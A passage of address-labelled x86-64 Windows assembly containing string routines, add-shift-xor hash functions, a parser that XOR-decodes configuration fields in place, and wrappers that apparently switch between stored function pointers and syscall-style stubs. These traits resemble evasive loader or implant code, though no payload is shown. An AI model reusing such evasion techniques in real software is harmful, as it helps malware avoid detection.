    add eax, ecx
.L2b22:
    or edx, eax
.L2b24:
    movsx rax, dl
.L2b28:
    movzx edx, byte ptr [r9 - 1]
.L2b2d:
    or r8, rax
.L2b30:
    test dl, dl
.L2b32:
    jne short .L2b08
.L2b34:
    mov rax, r8
.L2b37:
    ret
.L2b38:
    nop
.L2b39:
    nop
.L2b3a:
    nop
.L2b3b:
    nop
.L2b3c:
    nop
.L2b3d:
    nop
.L2b3e:
    nop
.L2b3f:
    nop
.L2b40:
    test rcx, rcx
.L2b43:
    je short .L2b70
.L2b45:
    test rdx, rdx
.L2b48:
    je short .L2b70
.L2b4a:
    xor r9d, r9d
.L2b4d:
    test r8, r8
.L2b50:
    je short .L2b6a
.L2b52:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2b58:
    movzx eax, byte ptr [rdx + r9]
.L2b5d:
    mov byte ptr [rcx + r9], al
.L2b61:
    add r9, 1
.L2b65:
    cmp r8, r9
.L2b68:
    jne short .L2b58
.L2b6a:
    mov rax, rcx
.L2b6d:
    ret
.L2b6e:
    .byte 0x66,0x90   /* nop */
.L2b70:
    xor eax, eax
.L2b72:
    ret
.L2b73:
    nop
.L2b74:
    nop
.L2b75:
    nop
.L2b76:
    nop
.L2b77:
    nop
.L2b78:
    nop
.L2b79:
    nop
.L2b7a:
    nop
.L2b7b:
    nop
.L2b7c:
    nop
.L2b7d:
    nop
.L2b7e:
    nop
.L2b7f:
    nop
.L2b80:
    test rcx, rcx
.L2b83:
    je short .L2bb0
.L2b85:
    test rdx, rdx
.L2b88:
    je short .L2bb0
.L2b8a:
    xor eax, eax
.L2b8c:
    jmp short .L2b99
.L2b8e:
    .byte 0x66,0x90   /* nop */
.L2b90:
    add rax, 1
.L2b94:
    cmp r8b, r9b
.L2b97:
    jne short .L2bb8
.L2b99:
    movzx r8d, byte ptr [rcx + rax]
.L2b9e:
    movzx r9d, byte ptr [rdx + rax]
.L2ba3:
    test r8b, r8b
.L2ba6:
    jne short .L2b90
.L2ba8:
    movzx eax, r9b
.L2bac:
    neg eax
.L2bae:
    ret
.L2baf:
    nop
.L2bb0:
    xor eax, eax
.L2bb2:
    ret
.L2bb3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2bb8:
    movzx eax, r8b
.L2bbc:
    sub eax, r9d
.L2bbf:
    ret
.L2bc0:
    xor eax, eax
.L2bc2:
    test rcx, rcx
.L2bc5:
    je short .L2be0
.L2bc7:
    cmp byte ptr [rcx], 0
.L2bca:
    je short .L2be8
.L2bcc:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2bd0:
    add rax, 1
.L2bd4:
    cmp byte ptr [rcx + rax], 0
.L2bd8:
    jne short .L2bd0
.L2bda:
    ret
.L2bdb:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2be0:
    ret
.L2be1:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2be8:
    ret
.L2be9:
    nop
.L2bea:
    nop
.L2beb:
    nop
.L2bec:
    nop
.L2bed:
    nop
.L2bee:
    nop
.L2bef:
    nop
.L2bf0:
    test rcx, rcx
.L2bf3:
    je short .L2c40
.L2bf5:
    test rdx, rdx
.L2bf8:
    je short .L2c40
.L2bfa:
    movzx r9d, byte ptr [rdx]
.L2bfe:
    mov rax, rcx
.L2c01:
    test r9b, r9b
.L2c04:
    jne short .L2c14
.L2c06:
    jmp short .L2c3f
.L2c08:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2c10:
    add rcx, 1
.L2c14:
    movzx eax, byte ptr [rcx]
.L2c17:
    test al, al
.L2c19:
    je short .L2c40
.L2c1b:
    cmp r9b, al
.L2c1e:
    jne short .L2c10
.L2c20:
    mov r8d, r9d
.L2c23:
    xor eax, eax
.L2c25:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2c28:
    cmp byte ptr [rcx + rax], r8b
.L2c2c:
    jne short .L2c10
.L2c2e:
    add rax, 1
.L2c32:
    movzx r8d, byte ptr [rdx + rax]
.L2c37:
    test r8b, r8b
.L2c3a:
    jne short .L2c28
.L2c3c:
    mov rax, rcx
.L2c3f:
    ret
.L2c40:
    xor eax, eax
.L2c42:
    ret
.L2c43:
    nop
.L2c44:
    nop
.L2c45:
    nop
.L2c46:
    nop
.L2c47:
    nop
.L2c48:
    nop
.L2c49:
    nop
.L2c4a:
    nop
.L2c4b:
    nop
.L2c4c:
    nop
.L2c4d:
    nop
.L2c4e:
    nop
.L2c4f:
    nop
.L2c50:
    test rcx, rcx
.L2c53:
    je short .L2c60
.L2c55:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x2c70 */
.L2c5a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2c60:
    xor eax, eax
.L2c62:
    ret
.L2c63:
    nop
.L2c64:
    nop
.L2c65:
    nop
.L2c66:
    nop
.L2c67:
    nop
.L2c68:
    nop
.L2c69:
    nop
.L2c6a:
    nop
.L2c6b:
    nop
.L2c6c:
    nop
.L2c6d:
    nop
.L2c6e:
    nop
.L2c6f:
    nop
.L2c70:
    cmp word ptr [rcx], 0
.L2c74:
    je short .L2cbf
.L2c76:
    xor eax, eax
.L2c78:
    jmp short .L2ca3
.L2c7a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2c80:
    cmp word ptr [rcx + rax*2 + 4], 0
.L2c86:
    lea r8, [rax + 2]
.L2c8a:
    je short .L2caf
.L2c8c:
    cmp word ptr [rcx + rax*2 + 6], 0
.L2c92:
    lea r8, [rax + 3]
.L2c96:
    je short .L2caf
.L2c98:
    add rax, 4
.L2c9c:
    cmp word ptr [rcx + rax*2], 0
.L2ca1:
    je short .L2cb8
.L2ca3:
    cmp word ptr [rcx + rax*2 + 2], 0
.L2ca9:
    lea r8, [rax + 1]
.L2cad:
    jne short .L2c80
.L2caf:
    mov rax, r8
.L2cb2:
    ret
.L2cb3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2cb8:
    mov r8, rax
.L2cbb:
    mov rax, r8
.L2cbe:
    ret
.L2cbf:
    xor r8d, r8d
.L2cc2:
    jmp short .L2caf
.L2cc4:
    nop
.L2cc5:
    nop
.L2cc6:
    nop
.L2cc7:
    nop
.L2cc8:
    nop
.L2cc9:
    nop
.L2cca:
    nop
.L2ccb:
    nop
.L2ccc:
    nop
.L2ccd:
    nop
.L2cce:
    nop
.L2ccf:
    nop
.L2cd0:
    push r12
.L2cd2:
    push rsi
.L2cd3:
    mov rsi, rcx
.L2cd6:
    xor ecx, ecx
.L2cd8:
    push rbx
.L2cd9:
    mov rbx, rdx
.L2cdc:
    mov edx, 0x44
.L2ce1:
    sub rsp, 0x20
.L2ce5:
    call .L1900
.L2cea:
    mov edx, dword ptr [rbx + 0xc]
.L2ced:
    mov r12, rax
.L2cf0:
    mov rax, qword ptr [rbx]
.L2cf3:
    mov qword ptr [r12], rax
.L2cf7:
    mov eax, dword ptr [rbx + 8]
.L2cfa:
    mov dword ptr [r12 + 0xc], edx
.L2cff:
    mov dword ptr [r12 + 8], eax
.L2d04:
    test edx, edx
.L2d06:
    jne .L2e90
.L2d0c:
    mov edx, 0x11
.L2d11:
    add rbx, rdx
.L2d14:
    mov eax, dword ptr [rbx]
.L2d16:
    mov edx, dword ptr [rbx + 8]
.L2d19:
    mov dword ptr [r12 + 0x18], eax
.L2d1e:
    mov eax, dword ptr [rbx + 4]
.L2d21:
    mov dword ptr [r12 + 0x20], edx
.L2d26:
    mov dword ptr [r12 + 0x1c], eax
.L2d2b:
    test edx, edx
.L2d2d:
    jne short .L2d90
.L2d2f:
    mov ecx, 0xd
.L2d34:
    add rbx, rcx
.L2d37:
    mov edx, dword ptr [rbx]
.L2d39:
    mov dword ptr [r12 + 0x2c], edx
.L2d3e:
    test edx, edx
.L2d40:
    jne short .L2db9
.L2d42:
    mov ecx, 5
.L2d47:
    add rbx, rcx
.L2d4a:
    mov edx, dword ptr [rbx]
.L2d4c:
    mov dword ptr [r12 + 0x38], edx
.L2d51:
    test edx, edx
.L2d53:
    jne .L2e22
.L2d59:
    movzx edx, byte ptr [rbx + 5]
.L2d5d:
    mov dword ptr [rsi + 0x308], edx
.L2d63:
    test edx, edx
.L2d65:
    je short .L2d7c
.L2d67:
    mov eax, 6
.L2d6c:
    lea rcx, [rbx + rax]
.L2d70:
    call .L1900
.L2d75:
    mov qword ptr [rsi + 0x310], rax
.L2d7c:
    add rsp, 0x20
.L2d80:
    mov rax, r12
.L2d83:
    pop rbx
.L2d84:
    pop rsi
.L2d85:
    pop r12
.L2d87:
    ret
.L2d88:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2d90:
    lea rcx, [rbx + 0xc]
.L2d94:
    call .L1900
.L2d99:
    mov ecx, dword ptr [r12 + 0x20]
.L2d9e:
    mov qword ptr [r12 + 0x24], rax
.L2da3:
    test ecx, ecx
.L2da5:
    je short .L2d2f
.L2da7:
    add rcx, 0xc
.L2dab:
    add rbx, rcx
.L2dae:
    mov edx, dword ptr [rbx]
.L2db0:
    mov dword ptr [r12 + 0x2c], edx
.L2db5:
    test edx, edx
.L2db7:
    je short .L2d42
.L2db9:
    lea rcx, [rbx + 4]
.L2dbd:
    call .L1900
.L2dc2:
    mov qword ptr [r12 + 0x30], rax
.L2dc7:
    mov rdx, rax
.L2dca:
    mov eax, dword ptr [r12 + 0x2c]
.L2dcf:
    test eax, eax
.L2dd1:
    je short .L2ded
.L2dd3:
    xor ecx, ecx
.L2dd5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2dd8:
    xor byte ptr [rdx + rcx], al
.L2ddb:
    mov eax, dword ptr [r12 + 0x2c]
.L2de0:
    add rcx, 1
.L2de4:
    mov rdx, qword ptr [r12 + 0x30]
.L2de9:
    cmp eax, ecx
.L2deb:
    ja short .L2dd8
.L2ded:
    mov rcx, rsi
.L2df0:
    xor r8d, r8d
.L2df3:
    call .Lde0
.L2df8:
    mov ecx, dword ptr [r12 + 0x2c]
.L2dfd:
    mov qword ptr [rsi + 0x210], rax
.L2e04:
    test ecx, ecx
.L2e06:
    je .L2d42
.L2e0c:
    add rcx, 4
.L2e10:
    add rbx, rcx
.L2e13:
    mov edx, dword ptr [rbx]
.L2e15:
    mov dword ptr [r12 + 0x38], edx
.L2e1a:
    test edx, edx
.L2e1c:
    je .L2d59
.L2e22:
    lea rcx, [rbx + 4]
.L2e26:
    call .L1900
.L2e2b:
    mov qword ptr [r12 + 0x3c], rax
.L2e30:
    mov rdx, rax
.L2e33:
    mov eax, dword ptr [r12 + 0x38]
.L2e38:
    test eax, eax
.L2e3a:
    je short .L2e55
.L2e3c:
    xor ecx, ecx
.L2e3e:
    .byte 0x66,0x90   /* nop */
.L2e40:
    xor byte ptr [rdx + rcx], al
.L2e43:
    mov eax, dword ptr [r12 + 0x38]
.L2e48:
    add rcx, 1
.L2e4c:
    mov rdx, qword ptr [r12 + 0x3c]
.L2e51:
    cmp eax, ecx
.L2e53:
    ja short .L2e40
.L2e55:
    mov rcx, rsi
.L2e58:
    call .Lb60
.L2e5d:
    mov eax, dword ptr [r12 + 0x38]
.L2e62:
    test eax, eax
.L2e64:
    je .L2d59
.L2e6a:
    movzx edx, byte ptr [rbx + rax + 4]
.L2e6f:
    add rax, 5
.L2e73:
    mov dword ptr [rsi + 0x308], edx
.L2e79:
    test edx, edx
.L2e7b:
    jne .L2d6c
.L2e81:
    add rsp, 0x20
.L2e85:
    mov rax, r12
.L2e88:
    pop rbx
.L2e89:
    pop rsi
.L2e8a:
    pop r12
.L2e8c:
    ret
.L2e8d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2e90:
    lea rcx, [rbx + 0x10]
.L2e94:
    call .L1900
.L2e99:
    mov edx, dword ptr [r12 + 0xc]
.L2e9e:
    mov qword ptr [r12 + 0x10], rax
.L2ea3:
    test edx, edx
.L2ea5:
    je .L2d0c
.L2eab:
    add rdx, 0x10
.L2eaf:
    jmp .L2d11
.L2eb4:
    nop
.L2eb5:
    nop
.L2eb6:
    nop
.L2eb7:
    nop
.L2eb8:
    nop
.L2eb9:
    nop
.L2eba:
    nop
.L2ebb:
    nop
.L2ebc:
    nop
.L2ebd:
    nop
.L2ebe:
    nop
.L2ebf:
    nop
.L2ec0:
    mov r8d, ecx
.L2ec3:
    movsx ecx, dl
.L2ec6:
    add ecx, r8d
.L2ec9:
    mov eax, ecx
.L2ecb:
    shr eax, 8
.L2ece:
    add eax, ecx
.L2ed0:
    mov ecx, eax
.L2ed2:
    shl ecx, 7
.L2ed5:
    xor eax, ecx
.L2ed7:
    ret
.L2ed8:
    nop
.L2ed9:
    nop
.L2eda:
    nop
.L2edb:
    nop
.L2edc:
    nop
.L2edd:
    nop
.L2ede:
    nop
.L2edf:
    nop
.L2ee0:
    mov r8d, ecx
.L2ee3:
    movzx ecx, dl
.L2ee6:
    add ecx, r8d
.L2ee9:
    mov eax, ecx
.L2eeb:
    shr eax, 8
.L2eee:
    add eax, ecx
.L2ef0:
    mov ecx, eax
.L2ef2:
    shl ecx, 7
.L2ef5:
    xor eax, ecx
.L2ef7:
    ret
.L2ef8:
    nop
.L2ef9:
    nop
.L2efa:
    nop
.L2efb:
    nop
.L2efc:
    nop
.L2efd:
    nop
.L2efe:
    nop
.L2eff:
    nop
.L2f00:
    push rbp
.L2f01:
    mov rbp, rsp
.L2f04:
    push r13
.L2f06:
    mov r13, r8
.L2f09:
    push r12
.L2f0b:
    mov r12, rdx
.L2f0e:
    push rbx
.L2f0f:
    mov rbx, rcx
.L2f12:
    and rsp, 0xfffffffffffffff0
.L2f16:
    sub rsp, 0xa0
.L2f1d:
    mov rax, qword ptr [rcx + 0x130]
.L2f24:
    mov qword ptr [rsp + 0x40], rdx
.L2f29:
    lea rdx, [rsp + 0x30]
.L2f2e:
    mov qword ptr [rsp + 0x48], r8
.L2f33:
    lea r8, [rsp + 0x2c]
.L2f38:
    mov dword ptr [rsp + 0x2c], 0
.L2f40:
    mov qword ptr [rsp + 0x30], rax
.L2f45:
    mov qword ptr [rsp + 0x38], 2
.L2f4e:
    call .L1a70
.L2f53:
    mov edx, dword ptr [rsp + 0x2c]
.L2f57:
    test edx, edx
.L2f59:
    jne short .L2f75
.L2f5b:
    movzx r8d, word ptr [rbx + 0x138]
.L2f63:
    test r8w, r8w
.L2f67:
    jne short .L2f80
.L2f69:
    mov rdx, r13
.L2f6c:
    mov rcx, r12
.L2f6f:
    call qword ptr [rbx + 0x130]
.L2f75:
    lea rsp, [rbp - 0x18]
.L2f79:
    pop rbx
.L2f7a:
    pop r12
.L2f7c:
    pop r13
.L2f7e:
    pop rbp
.L2f7f:
    ret
.L2f80:
    mov r9, qword ptr [rbx + 0x140]
.L2f87:
    mov rdx, r13
.L2f8a:
    mov rcx, r12
.L2f8d:
    call .L4d
.L2f92:
    lea rsp, [rbp - 0x18]
.L2f96:
    pop rbx
.L2f97:
    pop r12
.L2f99:
    pop r13
.L2f9b:
    pop rbp
.L2f9c:
    ret
.L2f9d:
    nop
.L2f9e:
    nop
.L2f9f:
    nop
.L2fa0:
    push rbp
.L2fa1:
    mov rbp, rsp
.L2fa4:
    push r13
.L2fa6:
    mov r13, r8
.L2fa9:
    push r12
.L2fab:
    mov r12, rdx
.L2fae:
    push rdi
.L2faf:
    push rsi
.L2fb0:
    mov rsi, r9
.L2fb3:
    push rbx
.L2fb4:
    mov rbx, rcx
.L2fb7:
    and rsp, 0xfffffffffffffff0
.L2fbb:
    sub rsp, 0xc0
.L2fc2:
    mov rax, qword ptr [rcx + 0x160]
.L2fc9:
    mov rdi, qword ptr [rbp + 0x30]
.L2fcd:
    mov qword ptr [rsp + 0x60], rdx
.L2fd2:
    lea rdx, [rsp + 0x50]
.L2fd7:
    mov qword ptr [rsp + 0x50], rax
.L2fdc:
    mov eax, dword ptr [rbp + 0x38]
.L2fdf:
    mov qword ptr [rsp + 0x68], r8
.L2fe4:
    lea r8, [rsp + 0x4c]
.L2fe9:
    mov qword ptr [rsp + 0x80], rax
.L2ff1:
    mov eax, dword ptr [rbp + 0x40]
.L2ff4:
    mov dword ptr [rsp + 0x4c], 0
.L2ffc:
    mov qword ptr [rsp + 0x58], 6
.L3005:
    mov qword ptr [rsp + 0x70], r9
.L300a:
    mov qword ptr [rsp + 0x78], rdi
.L300f:
    mov qword ptr [rsp + 0x88], rax
.L3017:
    call .L1a70
.L301c:
    mov edx, dword ptr [rsp + 0x4c]
.L3020:
    test edx, edx
.L3022:
    jne short .L3050
.L3024:
    movzx eax, word ptr [rbx + 0x168]
.L302b:
    test ax, ax
.L302e:
    jne short .L3060
.L3030:
    mov eax, dword ptr [rbp + 0x40]
.L3033:
    mov r9, rdi
.L3036:
    mov r8, rsi
.L3039:
    mov rdx, r13
.L303c:
    mov rcx, r12
.L303f:
    mov dword ptr [rsp + 0x28], eax
.L3043:
    mov eax, dword ptr [rbp + 0x38]
.L3046:
    mov dword ptr [rsp + 0x20], eax
.L304a:
    call qword ptr [rbx + 0x160]
.L3050:
    lea rsp, [rbp - 0x28]
.L3054:
    pop rbx
.L3055:
    pop rsi
.L3056:
    pop rdi
.L3057:
    pop r12
.L3059:
    pop r13
.L305b:
    pop rbp
.L305c:
    ret
.L305d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3060:
    mov dword ptr [rsp + 0x30], eax
.L3064:
    mov eax, dword ptr [rbp + 0x40]
.L3067:
    mov r9, rdi
.L306a:
    mov r8, rsi
.L306d:
    mov rdx, qword ptr [rbx + 0x170]
.L3074:
    mov rcx, r12
.L3077:
    mov dword ptr [rsp + 0x28], eax
.L307b:
    mov eax, dword ptr [rbp + 0x38]
.L307e:
    mov qword ptr [rsp + 0x38], rdx
.L3083:
    mov rdx, r13
.L3086:
    mov dword ptr [rsp + 0x20], eax
.L308a:
    call .L3f
.L308f:
    lea rsp, [rbp - 0x28]
.L3093:
    pop rbx
.L3094:
    pop rsi
.L3095:
    pop rdi
.L3096:
    pop r12
.L3098:
    pop r13
.L309a:
    pop rbp
.L309b:
    ret
.L309c:
    nop
.L309d:
    nop
.L309e:
    nop
.L309f:
    nop
.L30a0:
    push rbp
.L30a1:
    xor eax, eax
.L30a3:
    mov rbp, rsp
.L30a6:
    push r15
.L30a8:
    push r14
.L30aa:
    mov r14, rdx
.L30ad:
    push r13
.L30af:
    push r12
.L30b1:
    mov r12d, r8d
.L30b4:
    push rdi
.L30b5:
    push rsi
.L30b6:
    mov rsi, r9
.L30b9:
    push rbx
.L30ba:
    mov rbx, rcx
.L30bd:
    and rsp, 0xfffffffffffffff0
.L30c1:
    sub rsp, 0xf0
.L30c8:
    mov rdx, qword ptr [rcx + 0x78]
.L30cc:
    cmp dword ptr [rbp + 0x48], 1
.L30d0:
    mov rdi, qword ptr [rbp + 0x38]
.L30d4:
    mov r13, qword ptr [rbp + 0x40]
.L30d8:
    sete al
.L30db:
    lea r8, [rsp + 0x7c]
.L30e0:
    mov r15, qword ptr [rbp + 0x58]
.L30e4:
    mov qword ptr [rsp + 0x80], rdx
.L30ec:
    shl rax, 2
.L30f0:
    lea rdx, [rsp + 0x80]
.L30f8:
    mov dword ptr [rsp + 0x7c], 0
.L3100:
    mov qword ptr [rsp + 0x88], 6
.L310c:
    mov qword ptr [rsp + 0x90], 0
.L3118:
    mov qword ptr [rsp + 0x98], r15
.L3120:
    mov qword ptr [rsp + 0xa0], rdi
.L3128:
    mov qword ptr [rsp + 0xa8], r13
.L3130:
    mov qword ptr [rsp + 0xb0], rax
.L3138:
    mov qword ptr [rsp + 0xb8], 0
.L3144:
    call .L1a70
.L3149:
    mov edx, dword ptr [rsp + 0x7c]
.L314d:
    mov qword ptr [r14], rax
.L3150:
    test edx, edx
.L3152:
    je short .L3170
.L3154:
    test rax, rax
.L3157:
    sete al
.L315a:
    movzx eax, al
.L315d:
    lea rsp, [rbp - 0x38]
.L3161:
    pop rbx
.L3162:
    pop rsi
.L3163:
    pop rdi
.L3164:
    pop r12
.L3166:
    pop r13
.L3168:
    pop r14
.L316a:
    pop r15
.L316c:
    pop rbp
.L316d:
    ret
.L316e:
    .byte 0x66,0x90   /* nop */
.L3170:
    movzx eax, word ptr [rbx + 0x108]
.L3177:
    test ax, ax
.L317a:
    jne short .L31c8
.L317c:
    mov rax, qword ptr [rbp + 0x68]
.L3180:
    mov qword ptr [rsp + 0x40], r15
.L3185:
    mov r8, rsi
.L3188:
    mov edx, r12d
.L318b:
    mov qword ptr [rsp + 0x28], r13
.L3190:
    mov r9, qword ptr [rbp + 0x30]
.L3194:
    mov rcx, r14
.L3197:
    mov qword ptr [rsp + 0x50], rax
.L319c:
    mov rax, qword ptr [rbp + 0x60]
.L31a0:
    mov qword ptr [rsp + 0x20], rdi
.L31a5:
    mov qword ptr [rsp + 0x48], rax
.L31aa:
    mov rax, qword ptr [rbp + 0x50]
.L31ae:
    mov qword ptr [rsp + 0x38], rax
.L31b3:
    mov eax, dword ptr [rbp + 0x48]
.L31b6:
    mov dword ptr [rsp + 0x30], eax
.L31ba:
    call qword ptr [rbx + 0x100]
.L31c0:
    jmp short .L315d
.L31c2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L31c8:
    mov dword ptr [rsp + 0x58], eax
.L31cc:
    mov rax, qword ptr [rbp + 0x68]
.L31d0:
    mov r8, rsi
.L31d3:
    mov rcx, r14
.L31d6:
    mov rdx, qword ptr [rbx + 0x110]
.L31dd:
    mov r9, qword ptr [rbp + 0x30]
.L31e1:
    mov qword ptr [rsp + 0x40], r15
.L31e6:
    mov qword ptr [rsp + 0x50], rax
.L31eb:
    mov rax, qword ptr [rbp + 0x60]
.L31ef:
    mov qword ptr [rsp + 0x60], rdx
.L31f4:
    mov edx, r12d
.L31f7:
    mov qword ptr [rsp + 0x48], rax
.L31fc:
    mov rax, qword ptr [rbp + 0x50]
.L3200:
    mov qword ptr [rsp + 0x28], r13
.L3205:
    mov qword ptr [rsp + 0x38], rax
.L320a:
    mov eax, dword ptr [rbp + 0x48]
.L320d:
    mov qword ptr [rsp + 0x20], rdi
.L3212:
    mov dword ptr [rsp + 0x30], eax
.L3216:
    call .L49
.L321b:
    jmp .L315d
.L3220:
    push rbp
.L3221:
    mov rbp, rsp
.L3224:
    push r13
.L3226:
    mov r13, r8
.L3229:
    push r12
.L322b:
    mov r12, rdx
.L322e:
    push rbx
.L322f:
    mov rbx, rcx
.L3232:
    and rsp, 0xfffffffffffffff0
.L3236:
    sub rsp, 0xa0
.L323d:
    mov rax, qword ptr [rcx + 0x88]
.L3244:
    mov qword ptr [rsp + 0x40], rdx
.L3249:
    lea rdx, [rsp + 0x30]
.L324e:
    mov qword ptr [rsp + 0x48], r8
.L3253:
    lea r8, [rsp + 0x2c]
.L3258:
    mov dword ptr [rsp + 0x2c], 0
.L3260:
    mov qword ptr [rsp + 0x30], rax
.L3265:
    mov qword ptr [rsp + 0x38], 2
.L326e:
    call .L1a70
.L3273:
    mov edx, dword ptr [rsp + 0x2c]
.L3277:
    xor eax, eax
.L3279:
    test edx, edx
.L327b:
    jne short .L3297
.L327d:
    movzx r8d, word ptr [rbx + 0x1c8]
.L3285:
    test r8w, r8w
.L3289:
    jne short .L32a8
.L328b:
    mov rdx, r13
.L328e:
    mov rcx, r12
.L3291:
    call qword ptr [rbx + 0x1c0]
.L3297:
    lea rsp, [rbp - 0x18]
.L329b:
    pop rbx
.L329c:
    pop r12
.L329e:
    pop r13
.L32a0:
    pop rbp
.L32a1:
    ret
.L32a2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L32a8:
    mov r9, qword ptr [rbx + 0x1d0]
.L32af:
    mov rdx, r13
.L32b2:
    mov rcx, r12
.L32b5:
    call .L4f
.L32ba:
    lea rsp, [rbp - 0x18]
.L32be:
    pop rbx
.L32bf:
    pop r12
.L32c1:
    pop r13
.L32c3:
    pop rbp
.L32c4:
    ret
.L32c5:
    nop
.L32c6:
    nop
.L32c7:
    nop
.L32c8:
    nop
.L32c9:
    nop
.L32ca:
    nop
.L32cb:
    nop
.L32cc:
    nop
.L32cd:
    nop
.L32ce:
    nop
.L32cf:
    nop
.L32d0:
    push rbp
.L32d1:
    mov rbp, rsp
.L32d4:
    push r13
.L32d6:
    mov r13, r8
.L32d9:
    push r12
.L32db:
    mov r12, rdx
.L32de:
    push rdi
.L32df:
    push rsi
.L32e0:
    mov rsi, r9
.L32e3:
    push rbx
.L32e4:
    mov rbx, rcx
.L32e7:
    and rsp, 0xfffffffffffffff0
.L32eb:
    sub rsp, 0xc0
.L32f2:
    mov rax, qword ptr [rcx + 0x148]
.L32f9:
    mov rdi, qword ptr [rbp + 0x38]
.L32fd:
    mov qword ptr [rsp + 0x60], rdx
.L3302:
    lea rdx, [rsp + 0x50]
.L3307:
    mov qword ptr [rsp + 0x50], rax
.L330c:
    mov eax, dword ptr [rbp + 0x30]
.L330f:
    mov qword ptr [rsp + 0x68], r8
.L3314:
    lea r8, [rsp + 0x4c]
.L3319:
    mov dword ptr [rsp + 0x4c], 0
.L3321:
    mov qword ptr [rsp + 0x58], 5
.L332a:
    mov qword ptr [rsp + 0x70], r9
.L332f:
    mov qword ptr [rsp + 0x78], rax
.L3334:
    mov qword ptr [rsp + 0x80], rdi
.L333c:
    call .L1a70
.L3341:
    mov edx, dword ptr [rsp + 0x4c]
.L3345:
    test edx, edx
.L3347:
    jne short .L336d
.L3349:
    movzx eax, word ptr [rbx + 0x150]
.L3350:
    test ax, ax
.L3353:
    jne short .L3380
.L3355:
    mov qword ptr [rsp + 0x20], rdi
.L335a:
    mov r9d, dword ptr [rbp + 0x30]
.L335e:
    mov r8, rsi
.L3361:
    mov rdx, r13
.L3364:
    mov rcx, r12
.L3367:
    call qword ptr [rbx + 0x148]
.L336d:
    lea rsp, [rbp - 0x28]
.L3371:
    pop rbx
.L3372:
    pop rsi
.L3373:
    pop rdi
.L3374:
    pop r12
.L3376:
    pop r13
.L3378:
    pop rbp
.L3379:
    ret
.L337a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3380:
    mov qword ptr [rsp + 0x20], rdi
.L3385:
    mov r9d, dword ptr [rbp + 0x30]
.L3389:
    mov r8, rsi
.L338c:
    mov rcx, r12
.L338f:
    mov rdx, qword ptr [rbx + 0x158]
.L3396:
    mov dword ptr [rsp + 0x28], eax
.L339a:
    mov qword ptr [rsp + 0x30], rdx
.L339f:
    mov rdx, r13
.L33a2:
    call .L43
.L33a7:
    lea rsp, [rbp - 0x28]
.L33ab:
    pop rbx
.L33ac:
    pop rsi
.L33ad:
    pop rdi
.L33ae:
    pop r12
.L33b0:
    pop r13
.L33b2:
    pop rbp
.L33b3:
    ret
.L33b4:
    nop
.L33b5:
    nop
.L33b6:
    nop
.L33b7:
    nop
.L33b8:
    nop
.L33b9:
    nop
.L33ba:
    nop
.L33bb:
    nop
.L33bc:
    nop
.L33bd:
    nop
.L33be:
    nop
.L33bf:
    nop
.L33c0:
    sub rsp, 0x48
.L33c4:
    movzx eax, word ptr [rcx + 0x1f8]
.L33cb:
    mov r10, rdx
.L33ce:
    mov edx, r8d
.L33d1:
    mov r11, qword ptr [rsp + 0x78]
.L33d6:
    mov r8, r9
.L33d9:
    mov r9d, dword ptr [rsp + 0x70]
.L33de:
    test ax, ax
.L33e1:
    jne short .L3400
.L33e3:
    mov qword ptr [rsp + 0x70], r11
.L33e8:
    mov rax, qword ptr [rcx + 0x1f0]
.L33ef:
    mov rcx, r10
.L33f2:
    add rsp, 0x48
.L33f6:
    jmp rax
.L33f8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3400:
    mov rcx, qword ptr [rcx + 0x200]
.L3407:
    mov dword ptr [rsp + 0x28], eax
.L340b:
    mov qword ptr [rsp + 0x20], r11
.L3410:
    mov qword ptr [rsp + 0x30], rcx
.L3415:
    mov rcx, r10
.L3418:
    call .L53
.L341d:
    add rsp, 0x48
.L3421:
    ret
.L3422:
    nop
.L3423:
    nop
.L3424:
    nop
.L3425:
    nop
.L3426:
    nop
.L3427:
    nop
.L3428:
    nop
.L3429:
    nop
.L342a:
    nop
.L342b:
    nop
.L342c:
    nop
.L342d:
    nop
.L342e:
    nop
.L342f:
    nop
.L3430:
    push rbp
.L3431:
    mov rbp, rsp
.L3434:
    push r13
.L3436:
    mov r13, r8
.L3439:
    push r12
.L343b:
    mov r12, rdx
.L343e:
    push rsi
.L343f:
    mov rsi, r9
.L3442:
    push rbx
.L3443:
    mov rbx, rcx
.L3446:
    and rsp, 0xfffffffffffffff0
.L344a:
    sub rsp, 0xc0
.L3451:
    mov rax, qword ptr [rcx + 0x80]
.L3458:
    mov qword ptr [rsp + 0x60], r8
.L345d:
    lea r8, [rsp + 0x4c]
.L3462:
    mov qword ptr [rsp + 0x68], rdx
.L3467:
    lea rdx, [rsp + 0x50]
.L346c:
    mov dword ptr [rsp + 0x4c], 0
.L3474:
    mov qword ptr [rsp + 0x50], rax
.L3479:
    mov qword ptr [rsp + 0x58], 3
.L3482:
    mov qword ptr [rsp + 0x70], r9
.L3487:
    call .L1a70
.L348c:
    mov edx, dword ptr [rsp + 0x4c]
.L3490:
